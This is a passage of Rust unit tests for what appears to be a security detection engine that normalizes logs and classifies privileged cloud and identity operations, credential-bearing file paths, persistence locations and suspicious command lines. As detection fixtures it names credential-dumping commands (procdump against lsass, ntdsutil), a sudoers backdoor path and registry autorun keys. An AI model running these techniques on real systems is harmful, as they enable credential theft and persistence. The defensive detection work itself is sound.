            normalize_sensitive_file_path("/etc/sudoers.d/99-backdoor"),
            Some("/etc/sudoers.d/99-backdoor".to_string())
        );
        assert_eq!(
            normalize_sensitive_file_path("/home/dev/.kube/config"),
            Some(".kube/config".to_string())
        );
        assert_eq!(
            normalize_sensitive_file_path(r"C:\Windows\System32\config\SYSTEM"),
            Some(r"\system32\config\system".to_string())
        );
        assert_eq!(
            normalize_sensitive_file_path(r"C:\Windows\System32\config\SECURITY"),
            Some(r"\system32\config\security".to_string())
        );
        assert_eq!(
            normalize_registry_persistence_key(
                r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell"
            ),
            Some(r"\winlogon\shell".to_string())
        );
        assert_eq!(
            normalize_registry_persistence_key(
                r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\AppInit_DLLs"
            ),
            Some(r"\appinit_dlls".to_string())
        );
    }

    #[test]
    fn ua_family_classifies_scanners_sdks_scripts_cli_and_browsers() {
        assert_eq!(ua_family("Mozilla/5.0 (compatible; Nuclei/3.1)"), "scanner:nuclei");
        assert_eq!(ua_family("sqlmap/1.8.2#stable"), "scanner:sqlmap");
        assert_eq!(ua_family("Boto3/1.34.12 Python/3.11.7 Linux/6.1 Botocore/1.34.12"), "sdk:boto3");
        assert_eq!(ua_family("python-requests/2.31.0"), "script:python-requests");
        assert_eq!(ua_family("curl/8.7.1"), "cli:curl");
        assert_eq!(
            ua_family("Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"),
            "browser:chrome"
        );
        assert_eq!(
            ua_family("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36 Edg/126.0.0.0"),
            "browser:edge"
        );
        assert_eq!(ua_family(""), "unknown");
        assert_eq!(ua_family("-"), "unknown");
    }

    #[test]
    fn operation_family_and_privileged_table_cover_all_seven_ecosystems() {
        let privileged_cases = [
            (Some("aws"), "AttachRolePolicy", "iam:policy_write"),
            (Some("aws"), "CreateAccessKey", "iam:credential_create"),
            (Some("aws"), "UpdateAssumeRolePolicy", "iam:trust_policy_write"),
            (Some("aws"), "StopLogging", "audit:tamper"),
            (Some("aws"), "iam:PassRole", "iam:role_assignment"),
            (Some("aws"), "PassRole", "iam:role_assignment"),
            (Some("aws"), "kms:CreateGrant", "iam:policy_write"),
            (Some("aws"), "kms:Decrypt", "secret:read"),
            (Some("aws"), "kms:ScheduleKeyDeletion", "audit:tamper"),
            (Some("aws"), "secretsmanager:GetSecretValue", "secret:read"),
            (Some("aws"), "secretsmanager:BatchGetSecretValue", "secret:read"),
            (Some("aws"), "s3:DeletePublicAccessBlock", "network:exposure"),
            (Some("aws"), "s3:DeleteBucketPublicAccessBlock", "network:exposure"),
            (Some("aws"), "ec2:ModifySnapshotAttribute", "network:exposure"),
            (Some("aws"), "ec2:ModifyImageAttribute", "network:exposure"),
            (Some("aws"), "rds:ModifyDBSnapshotAttribute", "network:exposure"),
            (Some("azure"), "Microsoft.Authorization/roleAssignments/write", "iam:policy_write"),
            (Some("gcp"), "google.iam.v1.SetIamPolicy", "iam:policy_write"),
            (Some("gcp"), "CreateServiceAccountKey", "iam:credential_create"),
            (Some("okta"), "user.mfa.factor.deactivate", "iam:mfa_change"),
            (Some("okta"), "user.mfa.factor.reset", "iam:mfa_change"),
            (Some("okta"), "group.user_membership.add", "iam:role_assignment"),
            (Some("okta"), "policy.rule.update", "iam:policy_write"),
            (Some("okta"), "application.oauth2.grant", "iam:oauth_grant"),
            (Some("okta"), "user.lifecycle.unsuspend", "iam:credential_create"),
            (Some("okta"), "system.api_token.create", "iam:credential_create"),
            (Some("entra"), "Consent to application", "iam:oauth_grant"),
            (Some("entra"), "Add member to role", "iam:role_assignment"),
            (Some("github"), "protected_branch.destroy", "scm:protection_change"),
            (Some("github"), "two_factor_authentication.disable", "iam:mfa_change"),
            (Some("kubernetes"), "clusterrolebindings.create", "iam:policy_write"),
            (Some("kubernetes"), "secrets.list", "secret:read"),
            (Some("kubernetes"), "pods/exec.create", "compute:exec"),
        ];
        for (provider, op, expected_family) in privileged_cases {
            assert_eq!(
                operation_family(provider, op),
                expected_family,
                "provider={provider:?} op={op}"
            );
            assert!(
                is_privileged_operation(provider, op),
                "provider={provider:?} op={op} must be privileged"
            );
        }

        // Ordinary read operations — including bare SSM Parameter Store config reads — are NOT privileged.
        for routine in [
            "DescribeInstances",
            "ListBuckets",
            "GetParameter",
            "ssm:GetParameter",
            "GetParameters",
            "GetParametersByPath",
            "ssm:PutParameter",
        ] {
            assert!(
                !is_privileged_operation(Some("aws"), routine),
                "routine op {routine} must NOT be privileged by default"
            );
        }
        assert_eq!(operation_family(Some("aws"), "DescribeInstances"), "data:read");
        assert_eq!(operation_family(Some("aws"), "GetParameter"), "data:read");
        assert_eq!(operation_family(Some("aws"), "ssm:GetParameter"), "data:read");

        // Parameter-aware SSM secret helper escalates ONLY decrypted or secret-path reads.
        assert!(!is_privileged_ssm_parameter_read("ssm:GetParameter", false, Some("/app/prod/feature_flags")));
        assert!(is_privileged_ssm_parameter_read("ssm:GetParameter", true, Some("/app/prod/feature_flags")));
        assert!(is_privileged_ssm_parameter_read("GetParametersByPath", false, Some("/prod/secrets/db")));
        assert!(!is_privileged_ssm_parameter_read("DescribeInstances", true, Some("/prod/secrets")));
    }

    #[test]
    fn adversarial_utf8_and_empty_inputs_never_panic() {
        let repeated_fire = "🔥".repeat(2000);
        let nasty = [
            "",
            "\0\r\n\t",
            repeated_fire.as_str(),
            "https://🔥.example/🚀/ééé?a=1&🔥🔥=2#frag",
            "cmd 🔥🔥🔥🔥🔥 --flag=ééééééééééééééééééééééééééééééé",
            "arn:aws:sts::123456789012:assumed-role/Role/🔥-550e8400-e29b-41d4-a716-446655440000",
            "pod:🔥-0",
            "k8s:ns/🔥-12",
        ];
        for s in nasty {
            let _ = canonical_subject(s);
            let _ = route_template(s);
            let _ = skeletonize_cmdline(s);
            let _ = ua_family(s);
            let _ = operation_family(None, s);
            let _ = is_privileged_operation(None, s);
        }
    }

    #[test]
    fn route_cardinality_limiter_caps_distinct_hosts_and_cmdline_omits_empty_quote_spaces() {
        let mut limiter = RouteCardinalityLimiter::with_limits(3, 16);
        for i in 0..10 {
            let res = limiter.normalize_for_host(&format!("host-{i}.example.com"), "/v1/items");
            if i < 3 {
                assert_eq!(res.template, "/v1/items");
            } else {
                assert_eq!(res.template, OVERFLOW_ROUTE);
            }
        }
        assert_eq!(limiter.tracked_host_count(), 3);
        assert_eq!(limiter.overflow_hits(), 7);
        // Existing tracked host continues to work normally.
        assert_eq!(
            limiter.normalize_for_host("host-0.example.com", "/v1/orders").template,
            "/v1/orders"
        );

        // Empty quoted tokens MUST NOT leave double or trailing spaces.
        assert_eq!(skeletonize_cmdline(r#"cmd "" arg"#), "cmd arg");
        assert_eq!(skeletonize_cmdline(r#"cmd """#), "cmd");
        assert_eq!(skeletonize_cmdline(r#"'' cmd '' arg ''"#), "cmd arg");

        // Embedded 5+ digit KB/dated filenames fold consistently while keeping binary/MITRE names intact.
        assert_eq!(
            skeletonize_cmdline(r"C:\Windows\System32\msiexec.exe /i C:\Windows\SoftwareDistribution\Download\KB5040210.msi /quiet"),
            r"c:\windows\system32\msiexec.exe /i c:\windows\softwaredistribution\download\kb<NUM>.msi /quiet"
        );
        assert!(skeletonize_cmdline("procdump64.exe -ma lsass.exe").contains("procdump64.exe"));
        assert!(skeletonize_cmdline("ntdsutil create full C:\\Temp\\ntds_T1003").contains("ntds_t1003"));
        assert_eq!(
            skeletonize_cmdline(
                r"C:\Windows\System32\dllhost.exe /Processid:{ab8902b4-09ca-4bb6-b78d-a8f59079a8d5}"
            ),
            r"c:\windows\system32\dllhost.exe /processid:<GUID>"
        );
        assert_eq!(
            skeletonize_cmdline(
                "/usr/lib/jvm/java-21/bin/java -Xmx8g -Djava.io.tmpdir=/tmp/jvm_4a5f1b31 com.acme.LedgerService --instance=4201"
            ),
            "/usr/lib/jvm/java-21/bin/java -xmx8g -djava.io.tmpdir=/tmp/<TMP> com.acme.ledgerservice --instance=<NUM>"
        );
        assert_eq!(
            skeletonize_cmdline(
                "/usr/bin/python3 /home/ansible/.ansible/tmp/ansible-tmp-1798046134.444323-91823-49821fb/ansiballz_setup.py"
            ),
            "/usr/bin/python3 /home/ansible/.ansible/tmp/<TMP>/ansiballz_setup.py"
        );
    }

    #[test]
    fn enterprise_v2_ipc_handles_pod_hex_hostname_shapes_and_privileged_ops() {
        // 1. Chromium/Edge/Electron IPC handle tuples collapse cleanly to `<IPC_HANDLE>`.
        assert_eq!(
            skeletonize_cmdline(
                r"C:\Program Files\Google\Chrome\Application\chrome.exe --type=renderer --metrics-shmem-handle=4900,i,15368461780995133608,12373521340334241347,524288 --field-trial-handle=1852,i,1649111234567890,262144 --pseudonymization-salt-handle=1856,i,7300935 --enable-features=foo,bar"
            ),
            r"c:\program files\google\chrome\application\chrome.exe --type=renderer --metrics-shmem-handle=<IPC_HANDLE> --field-trial-handle=<IPC_HANDLE> --pseudonymization-salt-handle=<IPC_HANDLE> --enable-features=foo,bar"
        );

        // 2. 8-char hex container/pod/run IDs collapse cleanly to `<HEX>`.
        assert_eq!(
            skeletonize_cmdline(
                "/usr/bin/runc --root /run/containerd/runc/k8s.io start pod-456c1a5c"
            ),
            "/usr/bin/runc --root /run/containerd/runc/k8s.io start pod-<HEX>"
        );
        assert_eq!(
            skeletonize_cmdline("ctr run /var/lib/containerd/ctr-deadbeef/rootfs container-a1b2c3d4 build-12345678"),
            "ctr run /var/lib/containerd/ctr-<HEX>/rootfs container-<HEX> build-<HEX>"
        );
        // English words made of a-f without a container prefix are preserved.
        assert_eq!(
            skeletonize_cmdline("app --name=app-cascaded"),
            "app --name=app-cascaded"
        );

        // 3. `canonicalize_hostname_shape` collapses corporate templates vs rogue single-label/random boxes.
        assert_eq!(canonicalize_hostname_shape("WS-FIN-412.corp.local"), "ws-<A>-<N>");
        assert_eq!(canonicalize_hostname_shape("LT-ENG-020"), "lt-<A>-<N>");
        assert_eq!(canonicalize_hostname_shape("SRV-DC01"), "srv-<A><N>");
        assert_eq!(canonicalize_hostname_shape("APP-LNX-050"), "app-<A>-<N>");
        assert_eq!(canonicalize_hostname_shape("MAC-JSMITH"), "mac-<A>");
        assert_eq!(canonicalize_hostname_shape("DESKTOP-A9F2X1"), "desktop-<HEX>");
        assert_eq!(canonicalize_hostname_shape("DESKTOP-9X4K2M"), "desktop-<HEX>");
        assert_eq!(canonicalize_hostname_shape("zzblah"), "single:<A>");
        assert_eq!(canonicalize_hostname_shape("kali"), "single:<A>");
        assert_eq!(canonicalize_hostname_shape("pentest"), "single:<A>");
        assert_eq!(canonicalize_hostname_shape("ZZADD-BOX"), "zzadd-<A>");
        assert_eq!(canonicalize_hostname_shape("10.0.1.5"), "");
        assert_eq!(canonicalize_hostname_shape("-"), "");

        // 4. Expanded privileged cloud/K8s/GitHub/OAuth operations.
        for (prov, op) in [
            (Some("aws"), "sts:AssumeRole"),
            (Some("aws"), "ssm:SendCommand"),
            (Some("aws"), "ssm:StartSession"),
            (Some("aws"), "secretsmanager:GetSecretValue"),
            (Some("aws"), "kms:Decrypt"),
            (Some("aws"), "ec2:ModifySnapshotAttribute"),
            (Some("aws"), "eks:DescribeCluster"),
            (Some("aws"), "eks:GetToken"),
            (Some("kubernetes_audit"), "pods/exec"),
            (Some("kubernetes_audit"), "pods/attach"),
            (Some("kubernetes_audit"), "secrets/list"),
            (Some("kubernetes_audit"), "secrets/get"),
            (Some("kubernetes_audit"), "clusterrolebindings/create"),
            (Some("kubernetes_audit"), "rolebindings/create"),
            (Some("kubernetes_audit"), "daemonsets/create"),
            (Some("github_audit"), "personal_access_token.create"),
            (Some("github_audit"), "public_key.create"),
            (Some("github_audit"), "org.add_member"),
            (Some("github_audit"), "repo.access"),
            (Some("github_audit"), "workflows.modify"),
            (Some("github_audit"), "protected_branch.destroy"),
            (Some("okta"), "oauth.consent_grant"),
            (Some("entra"), "application.grant_permission"),
            (Some("okta"), "api_token.create"),
            (Some("okta"), "mfa.factor.deactivate"),
        ] {
            assert!(
                is_privileged_operation(prov, op),
                "expected privileged op for prov={prov:?} op={op}"
            );
        }
        assert!(!is_privileged_operation(Some("aws"), "AssumeRoleWithWebIdentity"));
        assert!(!is_privileged_k8s_pod_create("pods/create", Some(r#"{"securityContext":{"privileged":false}}"#)));
        assert!(is_privileged_k8s_pod_create("pods/create", Some(r#"{"securityContext":{"privileged":true}}"#)));
        assert!(is_privileged_k8s_pod_create("pods/create", Some(r#"{"volumes":[{"hostPath":{"path":"/"}}]}"#)));

        // 5. Privileged group, sensitive file, and registry persistence normalizers.
        assert_eq!(
            normalize_privileged_group_name("CN=Domain Admins,CN=Users,DC=corp,DC=local").as_deref(),
            Some("domain admins")
        );
        assert_eq!(
            normalize_privileged_group_name(r"CORP\Enterprise Admins").as_deref(),
            Some("enterprise admins")
        );
        assert_eq!(normalize_privileged_group_name("cluster-admin").as_deref(), Some("cluster-admin"));
        assert_eq!(normalize_privileged_group_name("wheel").as_deref(), Some("wheel"));
        assert_eq!(normalize_privileged_group_name("marketing-team"), None);

        assert_eq!(normalize_sensitive_file_path("/etc/shadow").as_deref(), Some("/etc/shadow"));
        assert_eq!(
            normalize_sensitive_file_path("/var/run/secrets/kubernetes.io/serviceaccount/token").as_deref(),
            Some("/var/run/secrets/kubernetes.io/serviceaccount/token")
        );
        assert_eq!(
            normalize_sensitive_file_path(r"C:\Windows\System32\config\SAM").as_deref(),
            Some(r"\system32\config\sam")
        );
        assert_eq!(
            normalize_sensitive_file_path("/home/alice/.ssh/id_ed25519").as_deref(),
            Some(".ssh/id_ed25519")
        );
        assert_eq!(
            normalize_sensitive_file_path("/home/dev/.aws/credentials").as_deref(),
            Some(".aws/credentials")
        );
        assert_eq!(
            normalize_registry_persistence_key(r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run\Updater").as_deref(),
            Some(r"\currentversion\run\updater")
        );
        assert_eq!(
            normalize_registry_persistence_key(r"HKLM\SYSTEM\CurrentControlSet\Services\EvilSvc\ImagePath").as_deref(),
            Some(r"\currentcontrolset\services\evilsvc")
        );
    }

    #[test]
    fn skeletonize_cmdline_collapses_truncated_b64_and_windows_correlation_vectors() {
        let edge_trunc = r#""C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /ping PD94bWwgdmVyc2lvbj0iMS4wIiBlbmNvZGluZz0iVVRGLTgiPz48cmVxdWVzdCBwcm90b2NvbD0iMy4wIiB1cGRhdGVyPSJPbWFoYSI...[truncated]"#;
        assert_eq!(
            skeletonize_cmdline(edge_trunc),
            r"c:\program files (x86)\microsoft\edgeupdate\microsoftedgeupdate.exe /ping <B64:64+>"
        );

        let ps_trunc = r#"powershell.exe -NoProfile -EncodedCommand UABvAHcAZQByAFMAaABlAGwAbAAgAC0ATgBvAFAAcgBvAGYAaQBsAGUA...[truncated]"#;
        assert_eq!(
            skeletonize_cmdline(ps_trunc),
            "powershell.exe -noprofile -encodedcommand <B64:32+>"
        );

        assert_eq!(
            skeletonize_cmdline(r"C:\Windows\System32\sihclient.exe /cv 0nzWNXnftk+99vM5+67ipw.0.1"),
            r"c:\windows\system32\sihclient.exe /cv <CV>"
        );
        assert_eq!(
            skeletonize_cmdline(r"C:\Windows\System32\upfc.exe /launchtype periodic /cv v7r5LVsvL0C8GZqq2Uy0wQ.0"),
            r"c:\windows\system32\upfc.exe /launchtype periodic /cv <CV>"
        );
    }

    #[test]
    fn normalize_sensitive_file_path_hive_boundaries_reject_systemprofile() {
        assert_eq!(
            normalize_sensitive_file_path(r"C:\Windows\System32\config\SYSTEM").as_deref(),
            Some(r"\system32\config\system")
        );
        assert_eq!(
            normalize_sensitive_file_path(r"C:\Windows\System32\config\SYSTEM.LOG1").as_deref(),
            Some(r"\system32\config\system")
        );
        assert_eq!(
            normalize_sensitive_file_path(r"C:\Windows\System32\config\SAM.sav").as_deref(),
            Some(r"\system32\config\sam")
        );
        assert_eq!(
            normalize_sensitive_file_path(r"C:\Windows\System32\config\SECURITY.LOG2").as_deref(),
            Some(r"\system32\config\security")
        );
        // v2.7.3-rc.4: Linux & macOS persistence paths + tightened Windows Start Menu Startup!
        assert_eq!(
            normalize_sensitive_file_path("/etc/crontab").as_deref(),
            Some("/etc/crontab")
        );
        assert_eq!(
            normalize_sensitive_file_path("/var/spool/cron/crontabs/root").as_deref(),
            Some("/var/spool/cron/root")
        );
        assert_eq!(
            normalize_sensitive_file_path("/usr/lib/systemd/system/backdoor.service").as_deref(),
            Some("/usr/lib/systemd/system/backdoor.service")
        );
        assert_eq!(
            normalize_sensitive_file_path("/home/dev/.config/systemd/user/agent.service").as_deref(),
            Some("/.config/systemd/user/agent.service")
        );
        assert_eq!(
            normalize_sensitive_file_path("/etc/ld.so.preload").as_deref(),
            Some("/etc/ld.so.preload")
        );
        assert_eq!(
            normalize_sensitive_file_path("/etc/pam.d/sshd").as_deref(),
            Some("/etc/pam.d/sshd")
        );
        assert_eq!(
            normalize_sensitive_file_path("/Users/alice/Library/LaunchAgents/com.evil.agent.plist").as_deref(),
            Some("/library/launchagents/com.evil.agent.plist")
        );
        assert_eq!(
            normalize_sensitive_file_path("/Library/LaunchDaemons/com.evil.daemon.plist").as_deref(),
            Some("/library/launchdaemons/com.evil.daemon.plist")
        );
        assert_eq!(
            normalize_sensitive_file_path("/home/alice/.bashrc").as_deref(),
            Some(".bashrc")
        );
        assert_eq!(
            normalize_sensitive_file_path(
                r"C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\evil.lnk"
            )
            .as_deref(),
            Some(r"\startup\evil.lnk")
        );
        // Linux app `/startup/` directory MUST NOT false-positive!
        assert_eq!(
            normalize_sensitive_file_path("/opt/myapp/startup/init.py"),
            None
        );

        // v2.7.3-rc.4: M365 trailing dot + 3007 ops + K8s `create pods`!
        assert!(is_privileged_operation(Some("microsoft_365"), "Consent to application."));
        assert!(is_privileged_operation(Some("microsoft_365"), "Disable strong authentication."));
        assert!(is_privileged_operation(Some("microsoft_365"), "Add member to role."));
        assert!(is_privileged_operation(Some("github_audit"), "two_factor_authentication.disabled"));
        assert!(is_privileged_operation(Some("github_audit"), "personal_access_token.created"));
        assert!(is_privileged_operation(Some("google_workspace"), "GRANT_DELEGATED_ADMIN_PRIVILEGES"));
        assert!(is_privileged_operation(Some("google_workspace"), "TURN_OFF_2_STEP_VERIFICATION"));
        assert!(is_privileged_k8s_pod_create("create pods", Some(r#"{"requestObject":{"spec":{"hostPID":true}}}"#)));
        assert!(!is_privileged_k8s_pod_create("create pods", Some(r#"{"requestObject":{"spec":{"containers":[]}}}"#)));
        // MUST NOT falsely match systemprofile or subdirectory paths!
        assert_eq!(
            normalize_sensitive_file_path(
                r"C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Windows\INetCache\foo.dat"
            ),
            None
        );
        assert_eq!(
            normalize_sensitive_file_path(r"C:\Windows\System32\config\systemprofile"),
            None
        );
        assert_eq!(
            normalize_sensitive_file_path(r"C:\Windows\System32\config\system\subdir\foo.bin"),
            None
        );
        assert_eq!(
            normalize_sensitive_file_path(r"C:\Windows\System32\config\securitycenter\state.dat"),
            None
        );
    }

    #[test]
    fn rc5_ephemeral_workload_folding_and_subject_cohort_derivation() {
        // 1. Strict 8..=10-char K8s ReplicaSet hashes + internal cluster FQDN stripping.
        assert_eq!(
            canonical_subject("api-worker-7f9d8c5b4a-x2k9p"),
            Some("api-worker".to_string())
        );
        // All-letter K8s base-32 5-char pod suffixes (~20% of real K8s pods!) MUST fold too!
        assert_eq!(
            canonical_subject("api-worker-7f9d8c5b4a-kprst"),
            Some("api-worker".to_string())
        );
        assert_eq!(
            canonical_subject("payments-api-6d8f9c7b54-zqfmn.prod.svc.cluster.local"),
            Some("payments-api".to_string())
        );
        assert_eq!(
            canonical_subject("api-worker-7f9d8c5b4a-x2k9p.prod.svc.cluster.local"),
            Some("api-worker".to_string())
        );
        assert_eq!(
            canonical_subject("api-worker-7f9d8c5b4a-x2k9p.prod.pod.cluster.local"),
            Some("api-worker".to_string())
        );
        assert_eq!(
            canonical_subject("payments-api-6d8f9c7b54-z9q8r"),
            Some("payments-api".to_string())
        );
        assert_eq!(
            canonical_subject("checkout-6b5f4a19c2-9k2p8.cluster.local"),
            Some("checkout".to_string())
        );
        // Real server hostnames and short 6..=7-char tokens MUST NEVER be over-folded!
        for preserved_server in [
            "srv-sql2019-node1",
            "web-prod01-east1",
            "db-pg16-node01",
            "app-v2026-main1",
            "dc-01",
            "srv-mssql2019-node1",
            "srv-win2022a-east1",
            "app-prod2026-main1",
            "service-v2024a-hello",
            "app-7f9d8c5b4a-stage",
            "app-7f9d8c5b4a-alpha",
            "app-7f9d8c5b4a-beta1",
            "app-7f9d8c5b4a-local",
            "app-7f9d8c5b4a-admin",
            "api-worker-7f9d8c-x2k9p",
            "db-01.corp.local",
            "app-01.ec2.internal",
        ] {
            assert_eq!(
                canonical_subject(preserved_server),
                Some(preserved_server.to_string()),
                "server hostname {preserved_server:?} must NEVER fold as an ephemeral pod"
            );
        }

        // 2. Expanded CI runner pools & bare `<prefix>-<id>` folding.
        assert_eq!(
            canonical_subject("gh-runner-04921"),
            Some("gh-runner".to_string())
        );
        assert_eq!(
            canonical_subject("gh-runner-04921.compute.internal"),
            Some("gh-runner".to_string())
        );
        assert_eq!(
            canonical_subject("gitlab-runner-a1b2c3d4"),
            Some("gitlab-runner".to_string())
        );
        assert_eq!(
            canonical_subject("gitlab-runner-prod-8491"),
            Some("prod".to_string())
        );
        assert_eq!(
            canonical_subject("buildkite-agent-0912"),
            Some("buildkite-agent".to_string())
        );
        assert_eq!(
            canonical_subject("jenkins-agent-linux-04"),
            Some("linux".to_string())
        );
        assert_eq!(
            canonical_subject("circleci-runner-9182"),
            Some("circleci-runner".to_string())
        );
        assert_eq!(
            canonical_subject("codebuild-deploy-550e8400-e29b-41d4-a716-446655440000"),
            Some("deploy".to_string())
        );
        assert_eq!(
            canonical_subject("codebuild-04921"),
            Some("codebuild".to_string())
        );

        // 3. Cloud ephemeral nodes: GKE, AKS VMSS, AWS ASG.
        assert_eq!(
            canonical_subject("gke-prod-default-pool-a1b2c3d4-9k2p"),
            Some("gke-prod-default-pool".to_string())
        );
        assert_eq!(
            canonical_subject("gke-prod-default-pool-a1b2c3d4-9k2p.c.myproj.internal"),
            Some("gke-prod-default-pool".to_string())
        );
        assert_eq!(
            canonical_subject("aks-agentpool-12345678-vmss000003"),
            Some("aks-agentpool".to_string())
        );
        assert_eq!(
            canonical_subject("web-prod-asg-i-0a1b2c3d4e5f67890"),
            Some("web-prod-asg".to_string())
        );
        assert_eq!(
            canonical_subject("web-prod-asg-i-0a1b2c3d4e5f67890.ec2.internal"),
            Some("web-prod-asg".to_string())
        );
        // Bare `<name>-<digits>` and EC2 instance IDs MUST NEVER be over-folded.
        for preserved in ["dev-01", "ws-fin-01", "alice-01", "i-0abc123def456"] {
            assert_eq!(
                canonical_subject(preserved),
                Some(preserved.to_string()),
                "must preserve {preserved}"
            );
        }

        // 4. `derive_subject_cohort`: host shapes + structural identity cohorts.
        assert_eq!(derive_subject_cohort("WS-FIN-412.corp.local", "host"), "ws-<A>-<N>");
        assert_eq!(derive_subject_cohort("SRV-DC01", "device"), "srv-<A><N>");
        assert_eq!(derive_subject_cohort("10.0.1.5", "host"), "default");
        assert_eq!(derive_subject_cohort("svc-backup-01", "user"), "svc");
        assert_eq!(derive_subject_cohort(r"CORP\svc-deploy", "service"), "svc");
        assert_eq!(derive_subject_cohort("sa-billing@proj.iam.gserviceaccount.com", "principal"), "sa");
        assert_eq!(derive_subject_cohort("bot-dependabot", "user"), "bot");
        assert_eq!(derive_subject_cohort("admin-alice@corp.example", "user"), "admin");
        assert_eq!(derive_subject_cohort("breakglass-01", "user"), "admin");
        assert_eq!(derive_subject_cohort("sre-ops/alice@corp.example", "iam_role"), "role:sre-ops");
        assert_eq!(
            derive_subject_cohort(
                "arn:aws:sts::123456789012:assumed-role/PlatformAdmin/alice@corp.example",
                "principal"
            ),
            "role:platformadmin"
        );
        assert_eq!(derive_subject_cohort("alice.smith@corp.example", "user"), "default");
        assert_eq!(derive_subject_cohort("unknown", "user"), "default");
    }

    #[test]
    fn engine_v2_normalizers_handle_cloud_principals_subnets_emails_and_paths() {
        // 1. cloud_principal: AWS IAM/STS, GCP SA & WIF, Azure/Entra principal ID & UPN.
        assert_eq!(
            normalize_cloud_principal(
                "arn:aws:sts::123456789012:assumed-role/DataRole/botocore-session-12345"
            )
            .as_deref(),
            Some("datarole")
        );
        assert_eq!(
            normalize_cloud_principal(
                "arn:aws:sts::123456789012:assumed-role/AdminRole/alice@corp.example"
            )
            .as_deref(),
            Some("adminrole/alice@corp.example")
        );
        assert_eq!(
            normalize_cloud_principal("arn:aws:iam::123456789012:root").as_deref(),
            Some("root:123456789012")
        );
        assert_eq!(
            normalize_cloud_principal("serviceAccount:deploy-bot@My-Proj.iam.gserviceaccount.com")
                .as_deref(),
            Some("deploy-bot@my-proj.iam.gserviceaccount.com")
        );
        assert_eq!(
            normalize_cloud_principal(
                "deleted:serviceAccount:old@proj.iam.gserviceaccount.com?uid=10928374"
            )
            .as_deref(),
            Some("old@proj.iam.gserviceaccount.com")
        );
        assert_eq!(
            normalize_cloud_principal(
                "principal://iam.googleapis.com/projects/123/locations/global/workloadIdentityPools/gh-pool/subject/repo:org/app"
            )
            .as_deref(),
            Some("gcp-wif:gh-pool/repo:org/app")
        );
        assert_eq!(
            normalize_cloud_principal("oid:{550E8400-E29B-41D4-A716-446655440000}").as_deref(),
            Some("550e8400-e29b-41d4-a716-446655440000")
        );
        assert_eq!(
            normalize_cloud_principal("upn:Alice.Smith@Contoso.COM").as_deref(),
            Some("alice.smith@contoso.com")
        );
        assert_eq!(normalize_cloud_principal("unknown"), None);
        assert_eq!(normalize_cloud_principal("   "), None);

        // 2. ip_subnet: IPv4 /24, IPv6 /48, CIDR, SocketAddr, IPv4-mapped IPv6, invalid.
        assert_eq!(
            normalize_ip_subnet("198.51.100.42").as_deref(),
            Some("198.51.100.0/24")
        );
        assert_eq!(
            normalize_ip_subnet("198.51.100.42:54321").as_deref(),
            Some("198.51.100.0/24")
        );
        assert_eq!(
            normalize_ip_subnet("10.20.30.40/32").as_deref(),
            Some("10.20.30.0/24")
        );
        assert_eq!(
            normalize_ip_subnet("::ffff:203.0.113.99").as_deref(),
            Some("203.0.113.0/24")
        );
        assert_eq!(
            normalize_ip_subnet("2001:db8:abcd:0012::42").as_deref(),
            Some("2001:db8:abcd::/48")
        );
        assert_eq!(
            normalize_ip_subnet("[2001:db8:abcd:99::1]:443").as_deref(),
            Some("2001:db8:abcd::/48")
        );
        assert_eq!(normalize_ip_subnet("not-an-ip"), None);
        assert_eq!(normalize_ip_subnet(""), None);

        // 3. email_domain: display names, angle brackets, trailing dot, invalid.
        assert_eq!(
            normalize_email_domain("<Alice.Smith@Partner.EXAMPLE.com.>").as_deref(),
            Some("partner.example.com")
        );
        assert_eq!(
            normalize_email_domain("\"Bob Jones\" <bob@Sub.Corp.IO.>").as_deref(),
            Some("sub.corp.io")
        );
        assert_eq!(normalize_email_domain("@nodomain"), None);
        assert_eq!(normalize_email_domain("no-at-sign"), None);
        assert_eq!(normalize_email_domain("a@b@c.com"), None);
        assert_eq!(normalize_email_domain("a@bad domain.com"), None);

        // 4. file_path: slashes, user profiles, SIDs, /proc/<pid>, GUIDs, temp files.
        assert_eq!(
            normalize_file_path(
                r"C:\Users\Alice\AppData\Local\Temp\550e8400-e29b-41d4-a716-446655440000\evil.dll"
            )
            .as_deref(),
            Some("c:/users/<user>/appdata/local/temp/<guid>/evil.dll")
        );
        assert_eq!(
            normalize_file_path(r"C:\$Recycle.Bin\S-1-5-21-3623811015-3361044348-30300820-1013\payload.exe")
                .as_deref(),
            Some("c:/$recycle.bin/<sid>/payload.exe")
        );
        assert_eq!(
            normalize_file_path("/proc/48123/exe").as_deref(),
            Some("/proc/<pid>/exe")
        );
        assert_eq!(
            normalize_file_path(r"C:\Windows\Temp\tmp_9a8b7c6d.sys").as_deref(),
            Some("c:/windows/temp/<tmp>.sys")
        );
        assert_eq!(
            normalize_file_path("/home/bob//bin/helper.so").as_deref(),
            Some("/home/<user>/bin/helper.so")
        );
        assert_eq!(normalize_file_path("   "), None);
    }

    #[test]
    fn fable_post_rebase_p1_2_privileged_op_ascii_parity_with_classify() {
        for &full in PRIVILEGED_OP_FULL_EXACT {
            assert!(
                is_privileged_operation_ascii(full),
                "full_exact '{full}' must match is_privileged_operation_ascii"
            );
            assert!(
                is_privileged_operation(None, full),
                "full_exact '{full}' must match is_privileged_operation(None, ...)"
            );
        }
        for &exact in PRIVILEGED_OP_EXACT {
            assert!(
                is_privileged_operation_ascii(exact),
                "exact '{exact}' must match is_privileged_operation_ascii"
            );
            assert!(
                is_privileged_operation(None, exact),
                "exact '{exact}' must match is_privileged_operation(None, ...)"
            );
            if !exact.contains(':') {
                let prefixed = format!("IAM:{}", exact.to_ascii_uppercase());
                assert_eq!(
                    is_privileged_operation_ascii(&prefixed),
                    is_privileged_operation(None, &prefixed),
                    "prefixed '{prefixed}' must agree across ASCII & canonical classifiers"
                );
            }
        }
        for &tail in PRIVILEGED_OP_TAIL {
            let dotted = format!("google.iam.admin.v1.{tail}");
            let slashed = format!("providers/service/{tail}");
            assert!(is_privileged_operation_ascii(&dotted));
            assert!(is_privileged_operation(None, &dotted));
            assert!(is_privileged_operation_ascii(&slashed));
